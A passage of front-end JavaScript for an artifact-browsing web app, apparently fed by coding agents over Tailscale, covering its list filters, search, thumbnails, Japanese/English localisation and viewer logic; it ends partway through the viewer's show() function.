// ==== Shared: focus rings, helpers, icons, state ==== (sections run top to bottom in this order: keep it)
addEventListener("pointerdown", () => document.documentElement.classList.add("ptr"), true);
addEventListener("keydown", e => { if (e.key === "Tab") document.documentElement.classList.remove("ptr"); }, true);
// A button that gets focus while using touch or a mouse (a tap, dialog.show() picking its first button, focus coming back on close)
// lets go of it, so no ring of any kind stays on it.
// Not inside a dialog: there WebKit hands focus back to what it picked, and the two fight (no ring shows there anyway).
addEventListener("focusin", e => { if (document.documentElement.classList.contains("ptr") && e.target.matches?.("button") && !e.target.closest("dialog")) e.target.blur(); }, true);
const $ = s => document.querySelector(s);
const el = (tag, props = {}, ...kids) => { const e = Object.assign(document.createElement(tag), props); e.append(...kids); return e; };

// The page is in Japanese, or in English (EN, en.js) on a device set to another language; the server answers in
// the same one (japanese() in http.go). t gives a text in it, with {0}, {1}… filled in.
const JA = /^ja\b/i.test(navigator.languages?.[0] || navigator.language || "ja"), LANG = JA ? "ja" : "en";
const t = (s, ...a) => (JA ? s : EN[s] ?? s).replace(/\{(\d)\}/g, (_, i) => a[i]);
if (!JA) { // the page's own texts and labels
  document.documentElement.lang = "en";
  const w = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT);
  for (let n; (n = w.nextNode());) { const s = n.data.trim(); if (s && !n.parentElement.closest("script, style")) n.data = n.data.replace(s, t(s)); }
  for (const e of document.querySelectorAll("[title], [aria-label], [placeholder]"))
    for (const at of ["title", "aria-label", "placeholder"]) if (e.hasAttribute(at)) e.setAttribute(at, t(e.getAttribute(at)));
}

// Static SVG strings only. Never interpolate artifact data into innerHTML (this is the privileged origin).
const P = 'fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" viewBox="0 0 24 24"';
const ICONS = {
  html: `<svg ${P}><path d="M8 8l-4 4 4 4M16 8l4 4-4 4M13.5 5l-3 14"/></svg>`,
  video: `<svg viewBox="0 0 24 24" fill="currentColor"><path d="M8 5.5v13a1 1 0 0 0 1.5.86l10.4-6.5a1 1 0 0 0 0-1.72L9.5 4.64A1 1 0 0 0 8 5.5z"/></svg>`,
  pdf: `<svg ${P}><path d="M14 3H7a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h10a2 2 0 0 0 2-2V8z"/><path d="M14 3v5h5M9 13h6M9 17h4"/></svg>`,
  image: `<svg ${P}><rect x="3" y="4" width="18" height="16" rx="3"/><circle cx="9" cy="10" r="1.8"/><path d="M21 16l-5-5-9 9"/></svg>`,
  doc: `<svg ${P}><path d="M14 3H7a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h10a2 2 0 0 0 2-2V8z"/><path d="M14 3v5h5M8.5 17v-5l2 2.5 2-2.5v5M16 12v5m-1.5-1.5L16 17l1.5-1.5"/></svg>`,
  file: `<svg ${P}><path d="M14 3H7a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h10a2 2 0 0 0 2-2V8z"/><path d="M14 3v5h5"/></svg>`,
  reload: `<svg ${P}><path d="M20 11a8 8 0 1 0-2.3 5.7M20 4v7h-7"/></svg>`,
  open: `<svg ${P}><path d="M14 4h6v6M20 4l-9 9M18 14v4a2 2 0 0 1-2 2H6a2 2 0 0 1-2-2V8a2 2 0 0 1 2-2h4"/></svg>`,
  trash: `<svg ${P}><path d="M4 7h16M10 11v6M14 11v6M6 7l1 12a2 2 0 0 0 2 2h6a2 2 0 0 0 2-2l1-12M9 7V4h6v3"/></svg>`,
  back: `<svg ${P}><path d="M15 5l-7 7 7 7"/></svg>`,
  up: `<svg ${P}><path d="M5 15l7-7 7 7"/></svg>`,
  down: `<svg ${P}><path d="M5 9l7 7 7-7"/></svg>`,
  next: `<svg ${P}><path d="M9 5l7 7-7 7"/></svg>`,
  side: `<svg ${P}><rect x="3" y="4" width="18" height="16" rx="3"/><path d="M9.5 4v16"/></svg>`,
  all: `<svg ${P}><rect x="4" y="4" width="6.5" height="6.5" rx="1.5"/><rect x="13.5" y="4" width="6.5" height="6.5" rx="1.5"/><rect x="4" y="13.5" width="6.5" height="6.5" rx="1.5"/><rect x="13.5" y="13.5" width="6.5" height="6.5" rx="1.5"/></svg>`,
  sparkle: `<svg ${P}><path d="M11 3.5l1.9 5.1 5.1 1.9-5.1 1.9L11 17.5l-1.9-5.1L4 10.5l5.1-1.9z"/><path d="M18.5 14.5l.8 2.2 2.2.8-2.2.8-.8 2.2-.8-2.2-2.2-.8 2.2-.8z"/></svg>`,
  search: `<svg ${P}><circle cx="11" cy="11" r="7"/><path d="M20 20l-3.5-3.5"/></svg>`,
  add: `<svg ${P}><path d="M12 5v14M5 12h14"/></svg>`,
  newver: `<svg ${P}><path d="M14 3H7a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h10a2 2 0 0 0 2-2V8z"/><path d="M14 3v5h5M12 11v6M9 14h6"/></svg>`,
  gear: `<svg ${P}><circle cx="12" cy="12" r="3"/><path d="M19.4 15a1.7 1.7 0 0 0 .3 1.8l.1.1a2 2 0 1 1-2.8 2.8l-.1-.1a1.7 1.7 0 0 0-1.8-.3 1.7 1.7 0 0 0-1 1.5V21a2 2 0 1 1-4 0v-.1a1.7 1.7 0 0 0-1.1-1.5 1.7 1.7 0 0 0-1.8.3l-.1.1a2 2 0 1 1-2.8-2.8l.1-.1a1.7 1.7 0 0 0 .3-1.8 1.7 1.7 0 0 0-1.5-1H3a2 2 0 1 1 0-4h.1a1.7 1.7 0 0 0 1.5-1.1 1.7 1.7 0 0 0-.3-1.8l-.1-.1a2 2 0 1 1 2.8-2.8l.1.1a1.7 1.7 0 0 0 1.8.3H9a1.7 1.7 0 0 0 1-1.5V3a2 2 0 1 1 4 0v.1a1.7 1.7 0 0 0 1 1.5 1.7 1.7 0 0 0 1.8-.3l.1-.1a2 2 0 1 1 2.8 2.8l-.1.1a1.7 1.7 0 0 0-.3 1.8V9a1.7 1.7 0 0 0 1.5 1H21a2 2 0 1 1 0 4h-.1a1.7 1.7 0 0 0-1.5 1z"/></svg>`,
  share: `<svg ${P}><path d="M12 15V3M8 7l4-4 4 4M7 11H6a2 2 0 0 0-2 2v6a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2v-6a2 2 0 0 0-2-2h-1"/></svg>`,
  edit: `<svg ${P}><path d="M4 20h4L19 9a2.8 2.8 0 0 0-4-4L4 16z"/><path d="M13.5 6.5l4 4"/></svg>`,
  bot: `<svg ${P}><rect x="4" y="8" width="16" height="12" rx="3"/><path d="M12 4v4M9 13v1.5M15 13v1.5"/></svg>`,
  comment: `<svg ${P}><path d="M5 5h14a2 2 0 0 1 2 2v8a2 2 0 0 1-2 2h-7l-4.5 3.5V17H5a2 2 0 0 1-2-2V7a2 2 0 0 1 2-2z"/></svg>`,
};
const icon = name => { const s = el("span", { className: "ic" }); s.innerHTML = ICONS[name]; return s; };
for (const [sel, name] of [["#gear", "gear"], ["#add", "add"], ["#addv", "newver"], ["#reload", "reload"], ["#vreload", "reload"], ["#full", "open"], ["#share", "share"], ["#edit", "edit"], ["#del", "trash"], ["#ask", "sparkle"], ["#cmt", "comment"], ["#ai-min", "down"], ["#back", "back"], ["#side", "side"]]) $(sel).append(icon(name));
$("[data-icon=search]").innerHTML = ICONS.search;

const KINDS = { HTML: ["html", "#ff6b3d"], 動画: ["video", "#8b5cf6"], PDF: ["pdf", "#e5484d"], Markdown: ["doc", "#3b82f6"], 画像: ["image", "#30a46c"], ファイル: ["file", "#8e8e93"] };
const kind = f => /\.html?$/i.test(f) ? "HTML" : /\.(mp4|mov|m4v|webm)$/i.test(f) ? "動画" : /\.pdf$/i.test(f) ? "PDF" : /\.(md|markdown)$/i.test(f) ? "Markdown" : /\.(png|jpe?g|gif|webp|svg|heic|heif|avif)$/i.test(f) ? "画像" : "ファイル";
// A file as a link to open it (a kind the viewer doesn't show, or a photo this browser can't draw, such as HEIC off Apple)
const fileLink = (url, name, k = "ファイル") => el("div", { className: "empty" }, capsule(k), el("a", { href: url, textContent: name, target: "_blank", style: "color:var(--link)" }));
const capsule = k => { const c = el("div", { className: "lead cap" }, icon(KINDS[k][0])); c.style.setProperty("--k", KINDS[k][1]); return c; };

const rtf = new Intl.RelativeTimeFormat(LANG, { numeric: "auto" });
// A list row's: beside a title of two lines, "59m ago" leaves it the room "59 minutes ago" takes
const rtfNarrow = new Intl.RelativeTimeFormat(LANG, { numeric: "auto", style: "narrow" });
function ago(iso, f = rtf) {
  const s = (Date.now() - new Date(iso)) / 1000;
  if (s < 60) return t("たった今");
  if (s < 3600) return f.format(-Math.floor(s / 60), "minute");
  if (s < 86400) return f.format(-Math.floor(s / 3600), "hour");
  if (s < 7 * 86400) return f.format(-Math.floor(s / 86400), "day");
  return new Date(iso).toLocaleDateString(LANG, { month: "short", day: "numeric" });
}
function group(iso) {
  const day = d => new Date(d).setHours(0, 0, 0, 0);
  const n = Math.round((day(Date.now()) - day(iso)) / 86400000);
  return t(n <= 0 ? "今日" : n === 1 ? "昨日" : n < 7 ? "7日以内" : "それ以前");
}

let filesURL = "", items = [], shown = "", srcFor = "", pinTried = "";
let seenHash = ""; // the hash show() last saw: a version that changes under the same one came with a refresh
// The artifact being viewed, whole (versions, files, comments: fetchOne). The list holds only rows of them.
let cur = null;
// AI に聞く (see aiAsk): status from the server (null: not known yet, false: asking failed), the version the talk
// is about, its turns, the running answer
let aiSt = null, aiFor = "", aiHist = [], aiCtl = null;
let gone = ""; // an artifact found deleted elsewhere (fetchOne): not asked for again

// ==== List: projects, devices, search, tags, rows ====
// all: every artifact's row (listRow in api.go); items: all narrowed by the search text and picked tags (client-side, one fetch).
let loadSeq = 0, all = [], sugs = [];
const picked = new Set();
// Project filter: "" all, NONE no project (a name can't hold a newline), else that project. Device filter: "" all, else
// the device that first published it (a row's device). Both remembered on this device.
const NONE = "\n";
let proj = "", dev = "", loaded = false;
try { proj = localStorage.getItem("artitail.project") || ""; dev = localStorage.getItem("artitail.device") || ""; } catch {}
function setProj(p) { proj = p; try { localStorage.setItem("artitail.project", p); } catch {} apply(); }
function setDev(d) { dev = d; try { localStorage.setItem("artitail.device", d); } catch {} apply(); }
// "tailscale_archifact" → TA, "sharp-vision" → SV, "artitail" → AR, "図解" → 図
function projBadge(p) {
  const w = p.split(/[-_.\s]+/).filter(Boolean);
  const t = w.length > 1 ? [...w[0]][0] + [...w[1]][0] : [...p].slice(0, /^[\x21-\x7e]/.test(p) ? 2 : 1).join("");
  let h = 0;
  for (const c of p.toLowerCase()) h = (h * 31 + c.codePointAt(0)) % 360;
  const b = el("span", { className: "proj", textContent: t.toUpperCase(), title: p });
  b.style.setProperty("--h", h);
  b.setAttribute("aria-hidden", "true");
  return b;
}
// Names differing only in case are one project, as the server finds them (?project=)
const inProj = a => !proj || (proj === NONE ? !a.project : (a.project || "").toLowerCase() === proj.toLowerCase());
const inDev = a => !dev || a.device === dev;
// After an upload or a move, keep the artifact in sight: switch to its project and device if the filters hide it
const follow = a => {
  const r = a && brief(a);
  if (r && !inDev(r)) setDev(r.device || "");
  if (r && !inProj(r)) setProj(r.project || NONE);
};
// A menu opens under its button (fixed: the popover is in the top layer, outside the list's layout)
for (const [btn, pop] of [["#proj", "#projm"], ["#dev", "#devm"]]) $(pop).addEventListener("beforetoggle", e => {
  if (e.newState !== "open") return;
  const b = $(btn).getBoundingClientRect();
  Object.assign($(pop).style, { left: b.left + "px", top: b.bottom + 4 + "px", minWidth: b.width + "px" });
});
// A filter menu (project, device): the button shows the choice cur with its count; the menu "" (all) and keys, with
// their counts (n), and set picks one
function menu(btn, pop, cur, keys, n, badge, label, set) {
  const count = k => k ? n.get(k) || 0 : all.length;
  pop.replaceChildren(...["", ...keys].map(k => {
    const b = el("button", { type: "button", onclick: () => { pop.hidePopover(); set(k); } },
      badge(k), el("span", { textContent: label(k) }), el("span", { className: "n", textContent: count(k) }));
    b.setAttribute("aria-pressed", String(k === cur));
    if (k === cur) b.setAttribute("aria-current", "true");
    return b;
  }));
  btn.replaceChildren(badge(cur), el("span", { className: "pl", textContent: t("{0}（{1}）", label(cur), count(cur)) }), icon("down"));
}
function clearTags() { picked.clear(); apply(); }
function pickTag(t) { picked.add(t); $("#q").value = ""; apply(); }
function pickSug([t, , by]) { if (by === "@") { $("#q").value = ""; setDev(t); } else pickTag(t); }
// A project's name as apply last found it spelled (the filter, the rows and the pickers all say it one way)
let spell = new Map();
const spelled = p => spell.get(p.toLowerCase())?.project ?? p;
function apply() {
  const raw = $("#q").value.trim().toLowerCase();
  // "#foo" looks for tags only, "@foo" for the device that first published it; plain text also searches titles,
  // descriptions, the kind (PDF, 画像…) and the entry's file name.
  const by = /^[#@]/.test(raw) ? raw[0] : "", q = by ? raw.slice(1) : raw;
  // A project is named as a person spelled it, if one did: a bot's spelling (store.go projectSpelling) never takes it over
  spell = new Map();
  for (const a of all) if (a.project) { const k = a.project.toLowerCase(), s = spell.get(k); if (!s || s.bot && !a.bot) spell.set(k, a); }
  const pname = p => p ? spelled(p) : NONE;
  if (proj) proj = pname(proj);
  const pn = new Map(), dn = new Map();
  for (const a of all) {
    pn.set(pname(a.project), (pn.get(pname(a.project)) || 0) + 1);
    if (a.device) dn.set(a.device, (dn.get(a.device) || 0) + 1);
  }
  if (loaded && proj && !pn.has(proj)) { proj = ""; try { localStorage.setItem("artitail.project", ""); } catch {} } // its last artifact went
  if (loaded && dev && !dn.has(dev)) { dev = ""; try { localStorage.setItem("artitail.device", ""); } catch {} }
  const names = [...pn.keys()].filter(p => p !== NONE).sort((x, y) => x.localeCompare(y, "ja"));
  $("#proj").hidden = !names.length && !proj;
  const allBadge = () => el("span", { className: "proj blank" }, icon("all"));
  menu($("#proj"), $("#projm"), proj, [...names, NONE], pn, p => p === NONE ? el("span", { className: "proj none" }) : p ? projBadge(p) : allBadge(),
    p => p === NONE ? t("プロジェクトなし") : p || t("すべてのプロジェクト"), setProj);
  // Under it, the devices: only with two or more to pick from (all from one Mac: nothing to narrow)
  const devs = [...dn.keys()].sort((x, y) => x.localeCompare(y, "ja"));
  $("#dev").hidden = devs.length < 2 && !dev;
  menu($("#dev"), $("#devm"), dev, devs, dn, d => d ? projBadge(d) : allBadge(), d => d ? "@" + d : t("すべての端末"), setDev); // "@": as the search picks one
  items = all.filter(a => inProj(a) && inDev(a) && [...picked].every(tag => (a.tags || []).includes(tag)) &&
    (!q || (by === "#" ? (a.tags || []).some(tag => tag.toLowerCase().includes(q)) : by === "@" ? (a.device || "").toLowerCase().includes(q)
      : [a.title, a.description || "", (a.tags || []).join(" "), t(kind(a.entry)), a.entry, a.project || ""].join("\n").toLowerCase().includes(q) || hitQ === q && hits.has(a.id))));
  const n = new Map();
  for (const a of all) for (const tag of a.tags || []) n.set(tag, (n.get(tag) || 0) + 1);
  // Suggestions: tags, or with "@" the devices (picking one sets the device picker)
  const m = by === "@" ? dn : n;
  sugs = raw ? [...m.keys()].filter(k => (by === "@" ? k !== dev : !picked.has(k)) && k.toLowerCase().includes(q))
    .sort((x, y) => m.get(y) - m.get(x) || x.localeCompare(y, "ja")).map(k => [k, m.get(k), by === "@" ? "@" : "#"]) : [];
  $("#tags").hidden = !picked.size;
  $("#tags").replaceChildren(...[...picked].map(tag => {
    const b = el("button", { onclick: () => { picked.delete(tag); apply(); } }, el("span", { textContent: "#" + tag }), el("b", { textContent: "×" }));
    b.setAttribute("aria-label", t("#{0} の絞り込みを解除", tag));
    return b;
  }));
  render(); show();
}
// Words in the artifacts' text (pages, Markdown, code, subtitles): the server reads their files, once typing pauses.
// The hits are of hitQ: another query's never pick rows.
let hits = new Map(), hitQ = "", hitSeq = 0, hitTimer = 0;
function findText(again) {
  clearTimeout(hitTimer);
  const q = $("#q").value.trim().toLowerCase(), seq = ++hitSeq;
  if (/^[#@]/.test(q) || [...q].length < 2) { if (hitQ) { hits = new Map(); hitQ = ""; apply(); } return; }
  if (q === hitQ && !again) return;
  hitTimer = setTimeout(async () => {
    const r = await fetch("/api/search?q=" + encodeURIComponent(q)).catch(() => null);
    const j = r?.ok ? await r.json().catch(() => null) : null;
    if (seq !== hitSeq || !j) return; // typed on since, or failed: the list's own matches stay
    hits = new Map(Object.entries(j.hits || {})); hitQ = q; apply();
  }, 300);
}
// The words found, the query marked (as text: the artifact's words never become markup here)
function hitLine(h, q) {
  const parts = h.text.split(new RegExp("(" + q.replace(/[.*+?^${}()|[\]\\]/g, "\\$&") + ")", "i"));
  return el("div", { className: "hit", title: h.file }, ...parts.map((s, i) => i % 2 ? el("mark", { textContent: s }) : s));
}
async function load() {
  const seq = ++loadSeq;
  try {
    const r = await fetch("/api/artifacts");
    if (!r.ok) throw new Error(r.status);
    const j = await r.json();
    if (seq !== loadSeq) return; // a newer refresh started; its result wins
    filesURL = j.files_url; all = j.artifacts; loaded = true; $("#ver-app").textContent = j.version || "";
    if (all.some(x => x.id === gone)) gone = ""; // back (a backup read in): it opens again
    for (const k of failedLeads) leads.delete(k); // thumbnails that failed get another try
    failedLeads.clear();
    const open = parseHash().id;
    if (open && gone !== open) fetchOne(open); // the one open as it is now (or deleted elsewhere)
    if (aiSt === false) aiStatus(); // the first try failed: until then no comments, AI に聞く or share links
    if (hitQ) findText(true); // new versions' text
    offline(false);
  } catch {
    if (seq !== loadSeq) return;
    // Keep showing what we had; the usual cause is Tailscale being off on this device.
    offline(true);
    return;
  }
  apply();
}
// While the banner shows, the list is read again every 5 s and when the device says it is online, until that works:
// the 30 s refresh runs only with an artifact open, and coming back to the app reads it only once
let retry = 0;
function offline(on) {
  $("#offline").hidden = !on;
  clearTimeout(retry);
  if (on) retry = setTimeout(load, 5000);
}
addEventListener("online", () => { if (!$("#offline").hidden) load(); });
// A whole artifact as a list row (what listRowOf in api.go makes of it: the image it leads with is leadImage's)
const brief = m => ({ id: m.id, title: m.title, description: m.description || undefined, tags: m.tags, project: m.project || undefined,
  device: m.versions[0].created_by || undefined, bot: m.versions[0].bot || undefined, entry: m.entry,
  version: m.version, updated: m.updated, image: kind(m.entry) === "画像" ? m.entry : m.files.find(f => kind(f) === "画像"), open_comments: (m.comments || []).filter(c => !c.done_in).length || undefined });
// A write's answer is the artifact as it is now: shown at once, even if the list refresh after it fails
let puts = 0; // writes answered: a read sent before one may be older than it (fetchOne)
function put(a) {
  puts++;
  if (a.id === parseHash().id) cur = a;
  const i = all.findIndex(x => x.id === a.id);
  if (i < 0) all.unshift(brief(a)); else all[i] = brief(a);
  apply();
}

const fileURL =(id, version, f) => `${filesURL}/${id}/v${version}/${f.split("/").map(encodeURIComponent).join("/")}`;

// Leading visual: an image file in the artifact (e.g. a poster), else the video's first frame, else a kind capsule.
// ponytail: no previews of HTML pages; add generated ones (headless) if they matter.
// Reuse leading visuals across refreshes: recreating a <video> thumbnail makes iOS reload it and sometimes paint nothing.
const leads = new Map(), failedLeads = new Set(), leadTries = new Map();
function lead(a) {
  const key = a.id + "/" + a.version;
  if (!leads.has(key)) leads.set(key, makeLead(a));
  return leads.get(key);
}
function makeLead(a) {
  const img = a.image;
  // Neither drew (offline, say): made again after the next list read (back online), not at every render (a keystroke);
  // twice at most, as a broken file never draws
  const forget = () => {
    const k = a.id + "/" + a.version, n = (leadTries.get(k) || 0) + 1;
    leadTries.set(k, n);
    if (n <= 2) failedLeads.add(k);
  };
  if (img) {
    // The server's small still of it (thumb.go), not a photo of several MB; a kind it can't read (WebP, HEIC…) 404s: the file itself
    // k=3: not the URL a browser kept an old still under (of the video before photos had them; of image-2 before 0.35)
    const i = el("img", { src: `/api/artifacts/${a.id}/thumb?v=${a.version}&k=3`, alt: "", loading: "lazy" });
    i.onerror = () => { i.onerror = () => { i.remove(); forget(); }; i.src = fileURL(a.id, a.version, img); };
    return el("div", { className: "lead" }, i);
  }
  if (kind(a.entry) === "動画") {
    // Server-rendered still (cached forever per version). Without ffmpeg on the server it 404s; fall back to the video's first frame.
    const box = el("div", { className: "lead" });
    const img = el("img", { src: `/api/artifacts/${a.id}/thumb?v=${a.version}&k=3`, alt: "", loading: "lazy" });
    img.onerror = () => img.replaceWith(el("video", { src: fileURL(a.id, a.version, a.entry) + "#t=0.1", muted: true, playsInline: true, preload: "metadata", onerror: forget }));
    box.append(img);
    return box;
  }
  return capsule(kind(a.entry));
}

// Row tags: the first two, then "+N" that unfolds the rest in place (rows keep one height).
// Pills sit inside the row's link: stop both the bubbling and the navigation.
const stop = f => e => { e.preventDefault(); e.stopPropagation(); f(e); };
// Tapped things that aren't buttons (a pill in a row's link, a photo): Tab reaches them, Enter or Space works them
// (and not the link around them)
const pressable = (e, f) => {
  e.tabIndex = 0;
  e.setAttribute("role", "button");
  e.addEventListener("keydown", k => { if (k.key === "Enter" || k.key === " ") { k.preventDefault(); k.stopPropagation(); f(); } });
  return e;
};
const botMark = () => { const b = icon("bot"); b.classList.add("botm"); b.title = t("ボット（タグ付きの端末）が公開しました"); b.setAttribute("role", "img"); b.setAttribute("aria-label", t("ボット")); return b; };
const tagPill = tag => pressable(el("span", { className: "pill tag", textContent: tag, title: t("#{0} で絞り込み", tag), onclick: stop(() => pickTag(tag)) }), () => pickTag(tag));
// All the tags, whole; fitTags hides those past the row's end and counts them in "+N", which shows them all
function tagPills(tags) {
  if (!tags.length) return [];
  const pills = tags.map(tagPill);
  const unfold = () => {
    const next = pills.find(p => p.hidden), had = document.activeElement === more;
    more.parentElement.classList.add("open"); pills.forEach(p => p.hidden = false); more.remove();
    if (had) next?.focus(); // the key that unfolded stays in the row, not back at the page's top
  };
  const more = pressable(el("span", { className: "pill tag more", title: t("残りのタグを表示"), onclick: stop(unfold) }), unfold);
  return [...pills, more];
}
// Reads every row first, then writes: two layouts for the whole list, not one per tag
function fitTags() {
  const rows = [...document.querySelectorAll("#items .m:not(.open)")].map(m => ({ m, more: m.querySelector(".more"), tags: [...m.querySelectorAll(".tag:not(.more)")] })).filter(r => r.more);
  // measured with the project name whole (.fit): it gives way only when not even "+N" fits beside it
  for (const r of rows) { r.m.classList.add("fit"); r.tags.forEach(p => p.hidden = false); r.more.hidden = false; r.more.textContent = "+" + r.tags.length; }
  for (const r of rows) { // positions, so gaps and margins count as laid out
    const end = r.m.getBoundingClientRect().right, x = [...r.tags, r.more].map(e => e.getBoundingClientRect().left);
    const mw = r.more.getBoundingClientRect().width;
    let n = r.tags.length;
    if (r.tags.at(-1).getBoundingClientRect().right > end) for (n = 0; n < r.tags.length && x[n + 1] + mw <= end; n++);
    r.n = r.m.clientWidth ? n : r.tags.length; // a hidden list (a phone showing the viewer) is fitted when it shows
  }
  for (const r of rows) { r.m.classList.remove("fit"); r.tags.forEach((p, i) => p.hidden = i >= r.n); r.more.hidden = r.n === r.tags.length; r.more.textContent = "+" + (r.tags.length - r.n); }
}
let itemsW = 0;
new ResizeObserver(([e]) => { if (e.contentRect.width !== itemsW) { itemsW = e.contentRect.width; fitTags(); } }).observe($("#items"));

// Rebuilt only on load (not on selection) so video thumbnails aren't refetched.
function render() {
  const rows = [];
  if (sugs.length) rows.push(el("li", { className: "group", textContent: t(sugs[0][2] === "@" ? "端末" : "タグ") }),
    ...sugs.map(sg => el("li", { className: "sug" }, el("button", { onclick: () => pickSug(sg) },
      el("span", { className: "h", textContent: sg[2] }), el("span", { textContent: sg[0] }), el("span", { className: "n", textContent: sg[1] })))));
  let g = "";
  const hq = hitQ === $("#q").value.trim().toLowerCase() ? hitQ : "";
  for (const a of items) { // server sorts newest first, so groups come out in order
    if (group(a.updated) !== g) rows.push(el("li", { className: "group", textContent: g = group(a.updated) }));
    rows.push(el("li", {}, el("a", { href: "#" + a.id },
      lead(a),
      el("div", { className: "info" },
        // the time beside the title only: the line under it is all the row's width
        el("div", { className: "tl" }, el("div", { className: "t", textContent: a.title }), el("span", { className: "when", textContent: ago(a.updated, rtfNarrow) })),
        el("div", { className: "m" }, // the open comments first: a long row cuts off its end
          ...((n => n ? [el("span", { className: "cmn", title: t("未対応のコメント {0}", n) }, icon("comment"), String(n))] : [])(a.open_comments)),
          ...(!proj && a.project ? [projBadge(spelled(a.project)), el("span", { className: "pn", textContent: spelled(a.project) })] : []),
          // with a device picked every row is from it: the mark would say nothing
          ...(a.bot && !dev ? [botMark()] : []),
          el("span", { textContent: `${t(kind(a.entry))}${a.version > 1 ? " · v" + a.version : ""}` }), ...tagPills(a.tags || [])),
        ...(hq && hits.has(a.id) ? [hitLine(hits.get(a.id), hq)] : [])))));
  }
  if (!items.length && !sugs.length) rows.push(el("li", { className: "empty" }, capsule("ファイル"),
    el("div", { textContent: t($("#q").value.trim() ? "見つかりません" : picked.size ? "このタグの成果物はありません"
      : proj && dev ? "このプロジェクトにこの端末の成果物はありません" : proj ? "このプロジェクトの成果物はありません" : "エージェントに publish_artifact を頼むと、ここに並びます") })));
  $("#items").replaceChildren(...rows);
  fitTags();
}

// ==== Viewer: the artifact shown, photos ====
// URL hash: #<id> (latest, follows new versions) or #<id>/v<N>.
function parseHash() {
  const [id, v] = location.hash.slice(1).split("/");
  return { id, v: v && /^v\d+$/.test(v) ? +v.slice(1) : 0 };
}

function mark() {
  const cur = "#" + parseHash().id;
  for (const a of document.querySelectorAll("#items a")) a.getAttribute("href") === cur ? a.setAttribute("aria-current", "true") : a.removeAttribute("aria-current");
}

// Files in upload order: image, image-2, … (the server sorts image-2.jpg before image.jpg)
const stem = f => f.replace(/\.[^./]*$/, "");
const byName = (x, y) => stem(x).localeCompare(stem(y), undefined, { numeric: true });

const narrow = matchMedia("(max-width: 599px)"); // one pane at a time, as the styles have it
narrow.addEventListener("change", () => show()); // folding or unfolding: the version menu's labels follow

function emptyViewer(text) {
  $("#body").replaceChildren(el("div", { className: "empty" }, capsule("ファイル"), el("div", { textContent: text })));
}

function show() {
  const { id, v: want } = parseHash();
  document.body.classList.toggle("open", !!id);
  mark();
  if (cur && cur.id !== id) cur = null; // another artifact's: never acted on from this one
  const a = cur;
  if (id && !a && gone !== id) fetchOne(id);
  const ver = a && a.versions.find(x => x.version === (want || a.version));
  // The version asked for is gone (deleted elsewhere): the latest, in place of it in the history
  if (a && want && !ver) {
    // Newer than the one read: just published, so read it again once before giving up on it
    if (want > a.version && pinTried !== location.hash) { pinTried = location.hash; fetchOne(a.id); return; }
    history.replaceState(null, "", "#" + a.id); return show();
  }
  const moved = location.hash !== seenHash; // not a refresh: another artifact or version was picked
  seenHash = location.hash;
  $("#del").hidden = $("#edit").hidden = $("#addv").hidden = $("#share").hidden = $("#full").hidden = !ver;
  const aiKey = ver ? `${a.id}/${ver.version}` : "";
  const cm = $("#ai").dataset.mode === "cm";
  if (aiKey !== aiFor) { // the talk belongs to one version; comments to the artifact (a new version is when they matter)
    const same = aiFor.split("/")[0] === a?.id;
    if (same && ver && !moved && ver.version > +aiFor.split("/")[1]) aiNewer(aiKey); // a refresh brought a newer one
    else {
      aiReset(aiKey);
      if (!(cm && same && ver)) $("#ai").close();
    }
  }
  $("#ask").hidden = !ver || !(aiSt?.on && aiSt.available && aiSt.owner);
  $("#cmt").hidden = !ver || !aiSt?.owner; // only the owner's comments reach their agent
  if ($(cm ? "#cmt" : "#ask").hidden && $("#ai").open) $("#ai").close();
  const open = (a?.comments || []).filter(c => !c.done_in).length;
  $("#cmt .n").hidden = !open; $("#cmt .n").textContent = open;
  $("#cmt").setAttribute("aria-label", open ? t("コメント（未対応 {0}）", open) : t("コメント"));
  if (cm && $("#ai").open) renderCm();
  // HTML, Markdown and SVG can also be read as text. On until another artifact is opened.
  const canSrc = ver && (["HTML", "Markdown"].includes(kind(ver.entry)) || /\.svg$/i.test(ver.entry));
  const src = canSrc && srcFor === a.id;
  $("#src").hidden = !canSrc;
  $("#dif").hidden = !ver || a.versions.indexOf(ver) < 1; // the first has nothing before it
  $("#src").setAttribute("aria-pressed", String(!!src));
  // Rebuilt on every show so a version published while viewing an old one appears.
  $("#ver").hidden = !a || a.versions.length < 2;
  // One pane: the menu shares its row with every button, so its labels are shorter (v3（最新）, v2 · 12/5)
  const day = x => new Date(x.created).toLocaleDateString(LANG, { month: narrow.matches ? "numeric" : "short", day: "numeric" });
  if (a) $("#ver").replaceChildren(...a.versions.slice().reverse().map(x =>
    el("option", { value: x.version, selected: x === ver, textContent: x.version !== a.version ? `v${x.version} · ${day(x)}` : t("v{0}（最新）", x.version) + (narrow.matches ? "" : " · " + day(x)) })));
  if (!ver) {
    shown = ""; $("#vsub").textContent = ""; $("#full").removeAttribute("href"); $("#vdesc").hidden = $("#vrel").hidden = true;
    $("#vt").textContent = a || gone === id ? "" : all.find(x => x.id === id)?.title || ""; // its row's title while it comes
    // Not found only once the server said so
    emptyViewer(t(!id ? "左の一覧から選んでください" : a || gone === id ? "見つかりません" : "読み込み中…"));
    return;
  }
  $("#vt").textContent = a.title;
  const desc = (a.description || "").trim();
  if ($("#vdesc").textContent !== desc) { $("#vdesc").textContent = desc; $("#vdesc").removeAttribute("aria-expanded"); } // text only
  $("#vdesc").hidden = !desc;
  descFit();
  // Related both ways: those it names, and those naming it; an id deleted since (or not in the list) is skipped
  const rel = all.filter(x => x.id !== a.id && (a.related?.includes(x.id) || x.related?.includes(a.id)));
  $("#vrel").replaceChildren(...rel.map(x => el("a", { href: "#" + x.id, textContent: x.title })));
  $("#vrel").hidden = !rel.length;
  const pics = ver.files.filter(f => kind(f) === "画像").length;
  $("#vsub").replaceChildren(...(a.project ? [projBadge(a.project)] : []), [kind(ver.entry) === "画像" && pics > 1 ? t("画像 {0} 枚", pics) : t(kind(ver.entry)), `v${ver.version}`, ago(ver.created), ver.created_by && (ver.bot ? t("{0}（{1}）", ver.created_by, t("ボット")) : ver.created_by), a.project, ...(a.tags || [])].filter(Boolean).join(" · "));
  // The files origin comes with the list: nothing is built before it (a frame of "" is refused, and shown would keep it)
  if (!filesURL) return emptyViewer(t("読み込み中…"));
